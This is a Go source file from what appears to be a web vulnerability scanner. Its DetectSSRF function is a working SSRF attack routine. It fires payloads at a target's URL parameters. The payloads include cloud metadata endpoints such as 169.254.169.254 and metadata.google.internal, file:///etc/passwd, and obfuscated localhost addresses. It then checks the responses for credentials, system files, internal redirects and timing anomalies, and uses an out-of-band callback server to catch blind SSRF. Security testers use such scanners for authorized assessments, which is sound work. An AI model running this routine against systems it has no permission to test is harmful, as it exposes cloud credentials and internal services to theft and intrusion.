package scanner

import (
	"fmt"
	"io"
	"net/http"
	"strings"
	"time"

	"alfannan/core"
)

type SSRFResult struct {
	URL       string `json:"url"`
	Param     string `json:"param"`
	Payload   string `json:"payload"`
	Callback  string `json:"callback,omitempty"`
	Detected  bool   `json:"detected"`
	Evidence  string `json:"evidence,omitempty"`
}

var ssrfParams = []string{
	"url", "uri", "path", "dest", "redirect", "page", "file", "load",
	"site", "html", "image", "img", "src", "link", "domain", "callback",
	"data", "location", "return", "target", "view", "dir", "show",
	"reference", "document", "folder", "root", "feed", "host", "port",
	"next", "config", "api", "endpoint", "proxy", "server", "redirect_uri",
	"return_to", "next", "continue", "ref",
}

var ssrfPayloads = []string{
	"http://169.254.169.254/latest/meta-data/",
	"http://169.254.169.254/latest/user-data/",
	"http://metadata.google.internal/computeMetadata/v1/",
	"http://100.100.100.200/latest/meta-data/",
	"http://localhost:22",
	"http://localhost:8080",
	"http://127.0.0.1:3306",
	"http://127.0.0.1:6379",
	"file:///etc/passwd",
	"file:///c:/windows/win.ini",
	"http://[::1]:80",
	"http://0.0.0.0:22",
	"http://127.1/",
	"http://2130706433/",
	"http://0x7f000001/",
	"http://0177.0.0.1/",
}

var ssrfBlindPayloads = []string{
	"http://127.0.0.1:9999/",
	"http://127.0.0.1:19999/",
	"http://10.0.0.1:22",
	"http://172.16.0.1:22",
	"http://192.168.1.1:22",
}

func DetectSSRF(target string, timeout int) []SSRFResult {
	var results []SSRFResult
	client := &http.Client{
		Timeout: time.Duration(timeout) * time.Second,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}

	oob := core.GetOOB()

	baselineStart := time.Now()
	baselineReq, _ := http.NewRequest("GET", target, nil)
	if baselineReq != nil {
		baselineReq.Header.Set("User-Agent", "Mozilla/5.0")
		baselineResp, _ := client.Do(baselineReq)
		if baselineResp != nil && baselineResp.Body != nil {
			io.ReadAll(baselineResp.Body)
			baselineResp.Body.Close()
		}
	}
	baselineTime := time.Since(baselineStart)

	for _, param := range ssrfParams {
		for _, payload := range ssrfPayloads {
			testURL := fmt.Sprintf("%s?%s=%s", target, param, payload)

			req, err := http.NewRequest("GET", testURL, nil)
			if err != nil {
				continue
			}
			req.Header.Set("User-Agent", "Mozilla/5.0 (X11; Linux x86_64)")

			start := time.Now()
			resp, err := client.Do(req)
			elapsed := time.Since(start)
			if err != nil {
				continue
			}
			resp.Body.Close()

			detected := false
			evidence := ""

			if resp.StatusCode == 200 {
				body := make([]byte, 2048)
				altReq, _ := http.NewRequest("GET", testURL, nil)
				altReq.Header.Set("User-Agent", "Mozilla/5.0")
				if altResp, err := client.Do(altReq); err == nil {
					n, _ := altResp.Body.Read(body)
					altResp.Body.Close()
					bodyStr := strings.ToLower(string(body[:n]))
					if strings.Contains(bodyStr, "meta-data") || strings.Contains(bodyStr, "ami-id") ||
						strings.Contains(bodyStr, "windows registry editor") || strings.Contains(bodyStr, "root:x:0:0") ||
						strings.Contains(bodyStr, "computeMetadata") || strings.Contains(bodyStr, "ssh-rsa") ||
						strings.Contains(bodyStr, "iam/") || strings.Contains(bodyStr, "instance-id") ||
						strings.Contains(bodyStr, "security-credentials") || strings.Contains(bodyStr, "aws") {
						detected = true
						evidence = "Cloud metadata or sensitive file content detected in response body"
					}
				}
			}

			if resp.StatusCode >= 300 && resp.StatusCode < 400 {
				loc := resp.Header.Get("Location")
				if loc != "" && (strings.HasPrefix(loc, "http://169.254") || strings.HasPrefix(loc, "http://127.") ||
					strings.HasPrefix(loc, "http://10.") || strings.HasPrefix(loc, "http://192.168.") ||
					strings.HasPrefix(loc, "http://[::1]") || strings.HasPrefix(loc, "http://0.") ||
					strings.HasPrefix(loc, "file://")) {
					detected = true
					evidence = fmt.Sprintf("Redirect to internal address: %s", loc)
				}
			}

			if resp.StatusCode == 403 || resp.StatusCode == 500 {
				body := make([]byte, 256)
				altReq, _ := http.NewRequest("GET", testURL, nil)
				altReq.Header.Set("User-Agent", "Mozilla/5.0")
				if altResp, err := client.Do(altReq); err == nil {
					altResp.Body.Read(body)
					altResp.Body.Close()
					bodyStr := strings.ToLower(string(body))
					if strings.Contains(bodyStr, "blocked") || strings.Contains(bodyStr, "denied") ||
						strings.Contains(bodyStr, "internal") || strings.Contains(bodyStr, "waf") ||
						strings.Contains(bodyStr, "forbidden") {
						detected = true
						evidence = "Potential SSRF blocked - endpoint processes internal requests"
					}
				}
			}

			// time-based blind detection: if response is significantly slower than baseline
			if !detected && elapsed > baselineTime*5 && elapsed > 2*time.Second {
				detected = true
				evidence = fmt.Sprintf("Time-based SSRF detection: response took %v vs baseline %v", elapsed.Round(time.Millisecond), baselineTime.Round(time.Millisecond))
			}

			if detected {
				results = append(results, SSRFResult{
					URL:      target,
					Param:    param,
					Payload:  payload,
					Detected: detected,
					Evidence: evidence,
				})
				break
			}
		}
		if len(results) > 0 {
			break
		}
	}

	// Blind SSRF testing with OOB callback if available
	if len(results) == 0 && oob != nil {
		for _, param := range ssrfParams {
			callbackID := oob.GenerateID()
			callbackURL := oob.CallbackURL(callbackID)

			payload := fmt.Sprintf("http://%s/cb/%s", callbackURL, callbackID)
			testURL := fmt.Sprintf("%s?%s=%s", target, param, payload)

			req, _ := http.NewRequest("GET", testURL, nil)
			req.Header.Set("User-Agent", "Mozilla/5.0")
			client.Do(req)

			callbacks := oob.WaitForCallback(callbackID, 5*time.Second)
			if len(callbacks) > 0 {
				results = append(results, SSRFResult{
					URL:      target,
					Param:    param,
					Payload:  payload,
					Callback: callbackURL,
					Detected: true,
					Evidence: fmt.Sprintf("OOB callback received from %s", callbacks[0].RemoteAddr),
				})
				break
			}
		}
	}

	if len(results) == 0 {
		for _, param := range ssrfParams {
			for _, payload := range ssrfBlindPayloads {
				testURL := fmt.Sprintf("%s?%s=%s", target, param, payload)
				req, _ := http.NewRequest("GET", testURL, nil)
				req.Header.Set("User-Agent", "Mozilla/5.0")
				start := time.Now()
				resp, err := client.Do(req)
				elapsed := time.Since(start)
				if err != nil {
					continue
				}
				resp.Body.Close()

				if elapsed > baselineTime*3 && elapsed > 1*time.Second {
					results = append(results, SSRFResult{
						URL:      target,
						Param:    param,
						Payload:  payload,
						Detected: true,
						Evidence: fmt.Sprintf("Timing anomaly: %v (potential SSRF to internal host)", elapsed.Round(time.Millisecond)),
					})
					break
				}
			}
			if len(results) > 0 {
				break
			}
		}
	}

	return results
}
